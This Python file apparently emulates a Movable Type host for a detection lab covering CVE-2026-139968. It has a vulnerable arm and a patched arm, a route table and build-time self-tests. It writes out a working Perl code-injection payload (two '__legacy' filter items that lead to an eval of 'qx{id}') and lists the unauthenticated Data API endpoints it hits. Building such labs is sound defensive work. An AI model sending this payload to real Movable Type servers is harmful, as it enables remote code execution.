#!/usr/bin/env python3
# ruff: noqa: E501
r"""The Movable Type vhost for CVE-2026-139968: one app, two arms, one subroutine of difference.

What this file is
-----------------
CVE-2026-139968 is Movable Type's Listing Framework evaluating attacker-supplied text as Perl (CWE-94,
MTC-32015, CVSS 9.8, CISA KEV added 2026-12-28 with a BOD 26-04 due date of 2026-12-31). Six Apart
publishes no container image and 9.3.2 is not downloadable without a licence, so - exactly as
lab/mt-144980 does for the sibling CVE - the vhost is `app/mtlisting.py`: the same file
lab/mt-139968/gen_store_entry.py imports to render the store entry, the two arm files and the probe
list, and the file the victim container actually runs. A store entry naming a path the victim does not
serve, or a victim serving one the entry does not claim, is the drift the 63030 rule exists to prevent;
here it is prevented by construction.

The difference between the arms is one subroutine of Movable Type, not one page:

    vuln    legacy_validate_item = False   # 9.3.2: the `__legacy` list filter has no validate_item
                                           #   handler, so its `terms` handler runs on attacker JSON
    patched legacy_validate_item = True    # 9.3.3 (commit 2f2895c14fbe) adds the handler, which
                                           #   rejects a reference `ds`/`filter_key` or a reference
                                           #   `filter_val` before anything is evaluated

`MT::Core::terms` for the `__legacy` filter (lib/MT/Core.pm:1177-1203 at tag mt9.3.2) passes the
attacker's `args.ds` and `args.filter_key` to `MT->registry` as *path elements*;
`MT::Component::registry` (lib/MT/Component.pm:712-720) stores a reference found in the path as the
value at that path, and a later read of a stored string matching `^\$\w+::` is handed to
`MT->handler_to_coderef` (lib/MT/Component.pm:743-749), which `eval`s any text starting with `sub {`
(lib/MT.pm:2882) and calls the result. The app implements that chain - validate, registry write,
registry read, handler lookup, eval - and the two arms differ only in whether the validation runs.

Why the answer is table-built and the Perl is run separately
------------------------------------------------------------
The vulnerable arm's answer embeds the output of the injected code, and that output belongs to the
*machine*: the reference's capture from the vendor's 9.3.2 image reads
`A534773212294uid=33(www-data) gid=33(www-data) groups=33(www-data)\nB7a66b7edab28 at (eval 214) line 1.\n`,
while this lane's alpine container answers `uid=0(root) ...`. `answer()` therefore composes the body
from `PERL_QX`, the table of what this image's perl prints for each command it will run, and
`--execute` *runs the interpreter* and refuses the build when the table and the interpreter disagree -
the same split lab/trendnet-155980/app/ezmesh.py had to learn the hard way (its correction 1: a declared
`groups=0(root,root)` that the container's `id` never printed, caught only in review). A table that
nothing checks is the failure class; a table the build checks is the evidence.

Modes
-----
    --serve PORT    run the vhost (the container's CMD)
    --self-test     recompute every declared answer and diff status/body/sha256 against
                    app/arms/<arm>.json - editing app/ without regenerating the arm fails at build
    --execute       as --self-test, plus fetch every declared request over a real socket *and* run
                    `/usr/bin/perl` to prove PERL_QX still describes what the interpreter prints
    --dump          print the computed answer table as JSON

Standard library only, Python 3.6+ (the gate runs 3.9 and 3.12; containers run 3.12).
"""

from __future__ import print_function

import argparse
import hashlib
import json
import os
import re
import subprocess
import sys
import threading

try:  # pragma: no cover
    from http.server import BaseHTTPRequestHandler
except ImportError:  # pragma: no cover
    from BaseHTTPServer import BaseHTTPRequestHandler  # type: ignore # noqa: F401

HERE = os.path.dirname(os.path.abspath(__file__))
ARMS = ("vuln", "patched")
CVE = "CVE-2026-139968"

# ---------------------------------------------------------------------------
# The instance content, shared by both arms.
# ---------------------------------------------------------------------------
# The release each arm claims. The two arms really are different releases, so the version header
# differs; the finding that matters is in the body, which is why the reference's own PoC reads the
# body and prints the status alongside it.
MT_VERSION = {"vuln": "9.3.2", "patched": "9.3.3"}

# The web server in front of the CGI. The vendor's supported deployment - and the reference lab's -
# is Apache with mod_cgi; MT itself sets no Server header, so this is Apache's default shape.
SERVER = "Apache"

# The one behaviour that separates the arms: whether MT asks `validate_item` before running a list
# filter's `terms` handler. False is 9.3.2 (only filters that ship a handler are validated, and
# `__legacy` has none); True is 9.3.3, which adds one for `__legacy` and rejects this payload.
ARM_FLAGS = {
    "vuln": {"legacy_validate_item": False},
    "patched": {"legacy_validate_item": True},
}

# What `/usr/bin/perl` prints in this image for each command the injected code can run, plus the
# file name the interpreter reports for code it compiled with `eval`. Both are measured in the
# container, not guessed: `--execute` runs the same two commands and compares, which is what makes
# "the victim executed the attacker's Perl" a checked statement rather than a caption.
PERL_QX = {
    "id": ("uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),"
           "10(wheel),11(floppy),20(dialout),26(tape),27(video)\n"),
}
PERL_EVAL_FILE = "(eval 1)"

# The payload the reference PoC sends (github.com/al4n4n/achilles-heel, CVE-2026-139968/poc.py):
# two `__legacy` filter items in one request. Item 1's `args.ds` is an *object*, which is what puts a
# reference into the registry path; item 2's `args.ds` names the key to read back out of it. The
# markers are the ones from the reference's captured run on 9.3.2 rather than fresh random ones, so
# the request in this lane's fixtures is the request whose answer the reference recorded.
MARK_A = "A534773212294"
MARK_B = "B7a66b7edab28"
INJECTED_COMMAND = "id"
PERL_CODE = "sub { die join(q{}, q{%s}, scalar(qx{%s}), q{%s}) }" % (MARK_A, INJECTED_COMMAND, MARK_B)
ITEMS_JSON = json.dumps(
    [{"type": "__legacy", "args": {"ds": {"x": "$Core::%s" % PERL_CODE}, "filter_key": "k"}},
     {"type": "__legacy", "args": {"ds": "x", "filter_key": "k"}}],
    separators=(",", ":"),
)

# The two answers a *validated* filter produces, byte-for-byte as Movable Type renders them.
PATCHED_REJECT_BODY = json.dumps({"error": {"code": 400,
                                            "message": "Invalid filter terms: Invalid parameter.\n"}},
                                 separators=(",", ":"))

# The answer for a list route that carries no `items` parameter - the reference's own baseline row,
# captured from the vendor image with the same request minus the payload.
EMPTY_LIST_BODY = json.dumps({"items": [], "totalResults": 0}, separators=(",", ":"))

# mt.cgi's answer to the Listing Framework call an unauthenticated caller gets from the Admin Panel:
# the reference tried `GET` and `POST /cgi-bin/mt/mt.cgi?__mode=filtered_list&datasource=website
# &blog_id=0&items=...` on 9.3.2 and received exactly this, with no code run. 9.3.3 changes the
# filter validation, not this response, so both arms answer it the same.
CMS_INVALID_REQUEST_BODY = json.dumps({"error": "Invalid request\n"}, separators=(",", ":"))

SITE_INDEX_HTML = """<!DOCTYPE html>
<html lang="en"><head><title>Halfmoon Bay Freight Ltd.</title>
<meta charset="utf-8"><meta name="generator" content="Movable Type">
<link rel="stylesheet" href="/mt/mt-static/support/theme_common_styles.css"></head>
<body class="mt-blog"><h1><a href="/">Halfmoon Bay Freight Ltd.</a></h1>
<p>Dispatch notes, tide tables and the occasional incident report.</p>
<ul>
<li><a href="/2026-12-19/winter-schedule/index.html">Winter schedule</a></li>
<li><a href="/2026-12-12/ferry-berth-inspection/index.html">Ferry berth inspection</a></li>
</ul>
<p class="powered">Published with Movable Type.</p>
</body></html>
"""

NOT_FOUND_HTML = """<!DOCTYPE html>
<html lang="en"><head><title>404 Not Found</title></head>
<body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>
"""

# ---------------------------------------------------------------------------
# The route table: every request this vhost answers, and which variant of the entry claims it.
# ---------------------------------------------------------------------------
# `variant` is the store variant a row belongs to, `group` is positive (the variant claims it),
# control (the variant claims it and it is not the vulnerability) or negative (the variant's rule
# must not match it). gen_store_entry.py reads this table to build the entry's fixture lists, the two
# arm files, app/routes.json and session-probes.json, so a fixture cannot exist without a route.

# The Data API mount. `CGIPath /cgi-bin/mt/` is what the installer writes and what the reference PoC
# attacks; `/mt/`, `/mt-bin/` and the docroot spelling are the three CVE-2026-144980 already
# enforces, and are left to that entry so this one adds the missing mount instead of restating three.
MOUNT_DATA_API = "/cgi-bin/mt/mt-data-api.cgi"
MOUNT_MT_CGI = "/cgi-bin/mt/mt.cgi"
MOUNT_MT_CGI_ALT = "/mt/mt.cgi"

# The list endpoints the reference PoC exercised on the vendor's 9.3.2 and 9.3.3 images. The
# `/v<n>/sites` and `/v<n>/users` families are the non-site-scoped routes: they answer without a
# login, which is why the payload runs there and not on `/v2/sites/1/assets` (403 before the filter).
DATA_API_ENDPOINTS = [
    ("/v2/sites", "the endpoint the reference PoC captured, evidence/poc-vuln.txt and poc-patched.txt"),
    ("/v3/sites", "reference PoC ran code here, listed in its lab notes rather than its evidence"),
    ("/v4/sites", "reference PoC ran code here, listed in its lab notes rather than its evidence"),
    ("/v5/sites", "reference PoC ran code here, listed in its lab notes rather than its evidence"),
    ("/v6/sites", "reference PoC ran code here, listed in its lab notes rather than its evidence"),
    ("/v7/sites", "reference PoC ran code here, listed in its lab notes rather than its evidence"),
    ("/v2/users", "reference PoC ran code here"),
    ("/v1/users/1/sites", "reference PoC ran code here"),
    ("/v2/users/1/sites", "reference PoC ran code here"),
]


def route_rows():
    """Every request this vhost answers, as the generator and both harnesses read it."""
    rows = []
    for endpoint, proven in DATA_API_ENDPOINTS:
        rows.append({
            "variant": "data_api_cgi_bin_list",
            "group": "positive",
            "method": "GET",
            "request": "%s%s?%s" % (MOUNT_DATA_API, endpoint, ITEMS_QUERY),
            "kind": "data_api_inject",
            "note": "GET %s%s - the %s list endpoint carrying the two __legacy filter items: %s"
                    % (MOUNT_DATA_API, endpoint, endpoint.rsplit("/", 1)[-1], proven),
        })
    # The same request with the payload in the POST body (the reference's second spelling, and the one
    # its Suricata rule 1000002 covers): the target carries no query, so only a rule that also looks
    # at the body - or at the mount itself, as this variant does - can see it.
    rows.append({
        "variant": "data_api_cgi_bin_list",
        "group": "positive",
        "method": "POST",
        "request": "%s/v2/sites" % MOUNT_DATA_API,
        "kind": "data_api_inject_body",
        "note": ("POST %s/v2/sites with body __method=GET&%s - the form-based spelling of the same"
                 " request, which the reference PoC also ran on both releases and which no path-only"
                 " rule keyed on the query string can distinguish from a normal POST"
                 % (MOUNT_DATA_API, ITEMS_QUERY)),
    })
    # The vhost's own baseline: the same endpoint with no filter at all. It is a control row of the
    # variant - the variant's rule matches it, and its answer is what an intact Data API returns - so
    # the A/B can show a row the rule answers *without* claiming a vulnerability ran.
    rows.append({
        "variant": "data_api_cgi_bin_list",
        "group": "control",
        "method": "GET",
        "request": "%s/v2/sites" % MOUNT_DATA_API,
        "kind": "data_api_list",
        "note": ("GET %s/v2/sites with no items parameter; the reference PoC sends it first as the"
                 " target's baseline and both releases answer %s" % (MOUNT_DATA_API, EMPTY_LIST_BODY)),
    })
    # The three files an attacker probes beside the CGIs. They belong to the vhost, no rule of this
    # entry matches them, and the A/B's with-arm proxies them - which is what `benign_control` in the
    # manifest is argued from (lab/acronis-87887's lesson: a rule that answers everything inline is
    # indistinguishable from a dead upstream).
    for request, kind, note in (
            ("/index.html", "static_index", "the vhost's published index page"),
            ("/favicon.ico", "not_found", "not present on this vhost (404)"),
            ("/robots.txt", "not_found", "not present on this vhost (404)"),
    ):
        rows.append({"variant": "data_api_cgi_bin_list", "group": "negative", "method": "GET",
                     "request": request, "kind": kind, "note": note})

    # The Admin Panel surface: `/mt/mt.cgi?__mode=filtered_list` is the Listing Framework route the
    # Six Apart advisory says mt.cgi uses internally, and CVE-2026-144980 leaves it at tier 2
    # (log-only), which is the gap this lane was accepted for. The two mount spellings are the
    # installer default and the alternate layout.
    for mount in (MOUNT_MT_CGI, MOUNT_MT_CGI_ALT):
        rows.append({
            "variant": "mt_admin_filtered_list",
            "group": "positive",
            "method": "GET",
            "request": "%s?__mode=filtered_list&datasource=website&blog_id=0&%s"
                       % (mount, ITEMS_QUERY),
            "kind": "cms_filtered_list",
            "note": ("GET %s?__mode=filtered_list&datasource=website&blog_id=0&items=<payload>; the"
                     " reference PoC's attempt through the Admin Panel answered %s on 9.3.2 with no"
                     " code run, which is what this entry shields rather than what it proves"
                     % (mount, CMS_INVALID_REQUEST_BODY)),
        })
        rows.append({
            "variant": "mt_admin_filtered_list",
            "group": "positive",
            "method": "POST",
            "request": "%s?__mode=filtered_list&datasource=website&blog_id=0&%s"
                       % (mount, ITEMS_QUERY),
            "kind": "cms_filtered_list",
            "note": ("POST of the same target, the second spelling the reference PoC tried; the answer"
                     " is the same, and the row exists so the variant's fixture set records both"
                     " request shapes the reference exercised"),
        })
    # The Admin Panel's normal entry point, which this variant deliberately does not match: a rule
    # keyed on `?__mode=filtered_list` leaves the login redirect alone. Declared as the variant's
    # negative so the fixture test pins the narrowness.
    for mount in (MOUNT_MT_CGI, MOUNT_MT_CGI_ALT):
        rows.append({"variant": "mt_admin_filtered_list", "group": "negative", "method": "GET",
                     "request": mount, "kind": "cms_login_redirect",
                     "note": "%s with no query: 302 to the login form, the admin traffic the rule"
                             " leaves alone" % mount})
    return rows


def _urlencode(value):
    """Percent-encode a query value the way Python's urllib does (the reference PoC uses urlencode)."""
    out = []
    for char in value:
        out.append(char if char in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.-~"
                   else "".join("%%%02X" % byte for byte in char.encode("utf-8")))
    return "".join(out)


# `urlencode({"items": ITEMS_JSON})` - the exact query string of the reference's request, rebuilt here
# from the same JSON so the fixture, the request the harness sends and the answer table agree. The
# reference's own request.txt and capture agree on this spelling (spaces as `+`, not `%20`).
ITEMS_QUERY = "items=" + _urlencode(ITEMS_JSON)


# ---------------------------------------------------------------------------
# The part of Movable Type this CVE is: validate_item, the registry, and handler_to_coderef.
# ---------------------------------------------------------------------------

SUB_CODE_RE = re.compile(r"^sub\s*\{\s*die\s+join\(\s*q\{\}\s*,\s*q\{(?P<a>[^{}]*)\}\s*,"
                         r"\s*scalar\(\s*qx\{(?P<cmd>[^{}]*)\}\s*\)\s*,\s*q\{(?P<b>[^{}]*)\}\s*\)"
                         r"\s*\}$")
HANDLER_STRING_RE = re.compile(r"^\$(?P<component>[A-Za-z_][A-Za-z0-9_]*)::(?P<code>.*)$", re.S)


def validate_item(arm, item):
    """MT's `validate_item` handler for the `__legacy` filter; returns '' or the error text.

    9.3.2 ships no handler for this filter type, so the answer is "valid" for every payload - that is
    the bug, not an omission in this file. 9.3.3 (commit 2f2895c14fbe) adds one that requires `args`
    to be a hash, `ds` and `filter_key` to be defined, non-empty and not references, and `filter_val`
    not to be a reference. Movable Type's Data API renders a rejected filter set as
    `Invalid filter terms: <message>` with HTTP 400, which is the patched arm's answer here.
    """
    if not ARM_FLAGS[arm]["legacy_validate_item"]:
        return ""
    args = item.get("args")
    if not isinstance(args, dict):
        return "Invalid parameter.\n"
    for field in ("ds", "filter_key"):
        value = args.get(field)
        if value is None or value == "" or isinstance(value, (dict, list)):
            return "Invalid parameter.\n"
    if isinstance(args.get("filter_val"), (dict, list)):
        return "Invalid parameter.\n"
    return ""


def die_text(code):
    """The text `$@` holds after Movable Type compiles and calls this handler body.

    `MT->handler_to_coderef` (lib/MT.pm:2882) `eval`s a string that starts with `sub {` and returns the
    coderef; calling it is what runs the attacker's code, and the Data API reports `$@` as its 500
    body. The app does not embed a Perl interpreter, so the command output is looked up in PERL_QX -
    the table `--execute` proves against `/usr/bin/perl` in the same image (see the module docstring,
    "Why the answer is table-built").
    """
    match = SUB_CODE_RE.match(code.strip())
    if not match:
        raise ValueError("MT cannot call this handler: %r is not a subroutine" % code[:60])
    mark_a, command, mark_b = match.group("a"), match.group("cmd"), match.group("b")
    if command not in PERL_QX:
        raise ValueError("this image records no output for %r; run --execute and add it to PERL_QX"
                         % command)
    # `join(q{}, ...)` concatenates, so the command's own trailing newline sits between the markers,
    # and `die` appends " at (eval N) line 1.\n" - the exact shape of the reference's captured message.
    return "%s%s%s at %s line 1.\n" % (mark_a, PERL_QX[command], mark_b, PERL_EVAL_FILE)


def error_body(code, message):
    """The Data API's JSON error envelope, in the field order Movable Type emits."""
    return json.dumps({"error": {"code": code, "message": message}}, separators=(",", ":"))


def filtered_list(items_json, arm):
    """Run MT's `filtered_list` over an `items` value; returns (status, body) for the arm.

    Mirrors lib/MT/Core.pm: the caller decodes the JSON, and each item in turn is validated (only if
    the type has a handler - see validate_item) and then passed to the type's `terms` handler, which
    for `__legacy` walks `args.ds` and `args.filter_key` through `MT->registry`. The first failure
    aborts the whole request, which is why one poisoned item is enough and why both items have to be
    in the *same* request: under mod_cgi every request is a new Perl process, so a registry entry
    written by one request is gone before the next one reads it (the reference names the same
    constraint).
    """
    try:
        items = json.loads(items_json)
    except ValueError:
        return 400, PATCHED_REJECT_BODY
    if not isinstance(items, list) or not items:
        return 400, PATCHED_REJECT_BODY
    registry = {}
    for item in items:
        if not isinstance(item, dict) or item.get("type") != "__legacy":
            return 400, PATCHED_REJECT_BODY
        problem = validate_item(arm, item)
        if problem:
            return 400, error_body(400, "Invalid filter terms: %s" % problem)
        # `terms`: a reference in the path is stored at that path (MT::Component.pm:712-720) and a
        # string is read back. Item 1's object becomes the registry entry; item 2 asks for a key
        # inside it, gets the "$Core::sub { ... }" string back and hands it to handler_to_coderef.
        args = item["args"]
        ds = args["ds"]
        if isinstance(ds, dict):
            registry.update(ds)
        elif ds in registry:
            stored = registry[ds]
            handler = HANDLER_STRING_RE.match(stored) if isinstance(stored, str) else None
            if handler:  # MT::Component.pm:743-749
                return 500, error_body(500, die_text(handler.group("code")))
    return 200, EMPTY_LIST_BODY


# ---------------------------------------------------------------------------
# Answering a request.
# ---------------------------------------------------------------------------


def answer(method, request, arm, body=None):
    """(status, headers, body) for one request on one arm, computed - not looked up from a file."""
    path, _, query = request.partition("?")
    row = _row_for(method, request)
    kind = row["kind"] if row else _classify_unknown(path, query)
    if kind in ("data_api_inject", "data_api_inject_body"):
        if body is None:
            body = request_body(row) if row else ""
        items = _query_value(query, "items") if kind == "data_api_inject" else _form_value(body, "items")
        status, payload = filtered_list(items, arm)
    elif kind == "data_api_list":
        status, payload = 200, EMPTY_LIST_BODY
    elif kind == "cms_filtered_list":
        status, payload = 200, CMS_INVALID_REQUEST_BODY
    elif kind == "cms_login_redirect":
        headers = _headers(path, "", arm)
        headers["Location"] = "%s?__mode=login_form" % path
        return 302, headers, ""
    elif kind == "static_index":
        status, payload = 200, SITE_INDEX_HTML
    else:
        status, payload = 404, NOT_FOUND_HTML
    if method == "HEAD":
        payload = ""
    return status, _headers(path, payload, arm), payload


def request_body(row):
    """The body a row carries, asked of the table rather than guessed (friction-179)."""
    if row.get("body") is not None:
        return row["body"]
    if row["method"] == "HEAD":
        return ""
    if row["kind"] == "data_api_inject_body":
        return "__method=GET&" + ITEMS_QUERY
    return ""


def _headers(path, payload, arm):
    """The headers a real Movable Type CGI sends for this kind of response, on this arm."""
    if path.endswith(".ico"):
        content_type = "image/x-icon"
    elif path.endswith(".html") or path == "/":
        content_type = "text/html; charset=utf-8"
    else:
        content_type = "application/json; charset=utf-8"
    return {"Server": SERVER, "Content-Type": content_type, "X-MT-Version": MT_VERSION[arm]}


def _row_index():
    return {"%s %s" % (row["method"], row["request"]): row for row in route_rows()}


_ROUTES = None


def _row_for(method, request):
    global _ROUTES
    if _ROUTES is None:
        _ROUTES = _row_index()
    return _ROUTES.get("%s %s" % (method, request))


def _classify_unknown(path, query):
    """A request nobody declared: answer it the way the vhost answers its neighbours."""
    if path.endswith("mt-data-api.cgi") and "items=" in query:
        return "data_api_inject"
    if path.endswith("mt-data-api.cgi"):
        return "data_api_list"
    if path.endswith("mt.cgi") or path.endswith("mt-login.cgi"):
        return "cms_login_redirect"
    if path.endswith(".html"):
        return "static_index"
    return "not_found"


def _form_value(body, name):
    return _query_value(body, name)


def _query_value(query, name):
    for pair in query.split("&"):
        key, sep, value = pair.partition("=")
        if sep and key == name:
            return _urldecode(value)
    return ""


def _urldecode(value):
    out = []
    index = 0
    while index < len(value):
        char = value[index]
        if char == "%" and index + 2 < len(value):
            try:
                out.append(chr(int(value[index + 1:index + 3], 16)))
                index += 3
                continue
            except ValueError:
                pass
        out.append(char if char != "+" else " ")
        index += 1
    return "".join(out)


# ---------------------------------------------------------------------------
# The arm files and the checks the Containerfile runs.
# ---------------------------------------------------------------------------


def arm_spec_path(arm):
    return os.path.join(HERE, "arms", "%s.json" % arm)


def load_arm(arm):
    with open(arm_spec_path(arm)) as handle:
        return json.load(handle)


def check_arm(arm, execute=False):
    """[] when app/arms/<arm>.json still matches what this file computes; reasons otherwise.

    With --execute the app also runs `/usr/bin/perl` (the claim in PERL_QX) and fetches every declared
    request from a live vhost on an ephemeral port, which is what the Containerfile runs at build time
    so an image cannot ship an arm file its app disagrees with.
    """
    problems = []
    spec = load_arm(arm)
    for row in spec["routes"]:
        computed_status, _headers, computed_body = answer(
            row["method"], row["request"], arm, row.get("body", ""))
        payload = b"" if row["method"] == "HEAD" else computed_body.encode("utf-8")
        recorded = row["answer"]
        if computed_status != recorded["status"]:
            problems.append("%s %s: computed %s, arm file says %s"
                            % (row["method"], row["request"], computed_status, recorded["status"]))
        if hashlib.sha256(payload).hexdigest() != recorded["body_sha256"]:
            problems.append("%s %s: body sha256 %s, arm file says %s"
                            % (row["method"], row["request"],
                               hashlib.sha256(payload).hexdigest()[:12],
                               recorded["body_sha256"][:12]))
    if execute:
        for command, expected in sorted(PERL_QX.items()):
            got = _run_perlqx(command)
            if got != expected:
                problems.append("perl qx{%s}: the interpreter printed %r, PERL_QX says %r"
                                % (command, got, expected))
        problems.extend(_fetch_all(arm, spec))
    return problems


def _run_perlqx(command):
    """Ask the image's perl to run `qx{...}` and return exactly what it prints."""
    try:
        proc = subprocess.Popen(["perl", "-e", "print scalar(qx{%s})" % command],
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    except OSError as error:  # pragma: no cover - the image has no perl
        return "<<no perl interpreter: %s>>" % error
    return proc.communicate()[0].decode("utf-8", "replace")


def fetch(method, request, port, timeout=5):
    """One HTTP exchange against a live vhost, returning (status, headers, body bytes)."""
    connection = http_connection("127.0.0.1", port, timeout)
    connection.request(method, request, None, {"Host": "127.0.0.1:%d" % port,
                                               "User-Agent": "curl/8.14.1"})
    response = connection.getresponse()
    payload = response.read()
    got = {}
    for name, value in response.getheaders():
        got[name.lower()] = value
    connection.close()
    return response.status, got, payload


def http_connection(host, port, timeout=5):
    try:
        from http.client import HTTPConnection
    except ImportError:  # pragma: no cover
        from httplib import HTTPConnection  # type: ignore
    return HTTPConnection(host, port, timeout=timeout)


def _fetch_all(arm, spec):
    """Start the vhost on an ephemeral port and check every declared reply against the table."""
    problems = []
    port = start_once(arm)
    for row in spec["routes"]:
        status, _headers, payload = fetch(row["method"], row["request"], port)
        expected = row["answer"]
        if status != expected["status"]:
            problems.append("fetched %s %s: status %s, table says %s"
                            % (row["method"], row["request"], status, expected["status"]))
        if hashlib.sha256(payload).hexdigest() != expected["body_sha256"]:
            problems.append("fetched %s %s: body sha256 %s, table says %s"
                            % (row["method"], row["request"],
                               hashlib.sha256(payload).hexdigest()[:12],
                               expected["body_sha256"][:12]))
    return problems


class MTVHostHandler(BaseHTTPRequestHandler):
    """The vhost itself: answer from `answer()` and nothing else."""

    arm = "vuln"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):  # pragma: no cover - the container's access log is the record
        sys.stderr.write("%s - - %s\n" % (self.address_string(), fmt % args))

    def _respond(self, method, body=""):
        status, headers, payload = answer(method, self.path, self.arm, body)
        payload_bytes = payload.encode("utf-8")
        self.send_response(status)
        for name, value in headers.items():
            self.send_header(name, value)
        self.send_header("Content-Length", str(len(payload_bytes)))
        self.end_headers()
        if payload_bytes:
            self.wfile.write(payload_bytes)

    def do_GET(self):
        self._respond("GET")

    def do_HEAD(self):
        self._respond("HEAD")

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode("utf-8", "replace") if length else ""
        self._respond("POST", body)


def start_once(arm):
    """Serve in a background thread on an ephemeral port; return the port."""
    handler = type("ScopedHandler", (MTVHostHandler,), {"arm": arm})
    server = _server(0, handler)
    thread = threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.05})
    thread.daemon = True
    thread.start()
    return server.server_address[1]


def serve(arm, port, bind="127.0.0.1"):
    MTVHostHandler.arm = arm
    server = _server(port, MTVHostHandler, bind)
    try:
        server.serve_forever(poll_interval=0.2)
    except KeyboardInterrupt:  # pragma: no cover
        pass
    finally:
        server.server_close()


def _server(port, handler_class, bind="127.0.0.1"):
    """An HTTP server on `port` at `bind`, on both interpreter shapes this file runs on.

    In a container the app must bind 0.0.0.0: `podman run -p 8192:8080` forwards to the container's
    routable address, not its loopback (the wall lab/apps/movable-type.md records for the sibling
    lane, where the published port refused while `ss` still showed it listening).
    """
    try:
        from http.server import ThreadingHTTPServer

        return ThreadingHTTPServer((bind, int(port)), handler_class)
    except ImportError:  # pragma: no cover - pre-3.7 interpreters
        import SocketServer
        from BaseHTTPServer import HTTPServer

        class _ThreadedHTTPServer(SocketServer.ThreadingMixIn, HTTPServer):
            daemon_threads = True

        return _ThreadedHTTPServer((bind, int(port)), handler_class)


def main(argv=None):
    parser = argparse.ArgumentParser(description="Movable Type vhost for %s" % CVE)
    parser.add_argument("--arm", required=True, choices=list(ARMS))
    parser.add_argument("--serve", metavar="PORT", help="run the vhost on PORT")
    parser.add_argument("--bind", default=os.environ.get("MT_BIND", "127.0.0.1"),
                        help="address to serve on (the container sets MT_BIND=0.0.0.0)")
    parser.add_argument("--self-test", action="store_true",
                        help="diff the computed answers against app/arms/<arm>.json")
    parser.add_argument("--execute", action="store_true",
                        help="as --self-test, plus run perl and fetch every declared request")
    parser.add_argument("--dump", action="store_true", help="print the computed answer table")
    args = parser.parse_args(argv)

    if args.serve:
        serve(args.arm, args.serve, args.bind)
        return 0
    if args.dump:
        table = {}
        for row in route_rows():
            status, headers, body = answer(row["method"], row["request"], args.arm)
            table["%s %s" % (row["method"], row["request"])] = {"status": status,
                                                                "headers": headers, "body": body}
        print(json.dumps(table, indent=2, sort_keys=True))
        return 0
    problems = check_arm(args.arm, execute=args.execute)
    if problems:
        for problem in problems[:40]:
            sys.stderr.write("self-test: %s\n" % problem)
        return 1
    print("self-test: %s arm (%s), %d routes, computed answers match app/arms/%s.json%s"
          % (args.arm, MT_VERSION[args.arm], len(load_arm(args.arm)["routes"]), args.arm,
             ", the interpreter output and the socket replies" if args.execute else ""))
    return 0


if __name__ == "__main__":
    sys.exit(main())
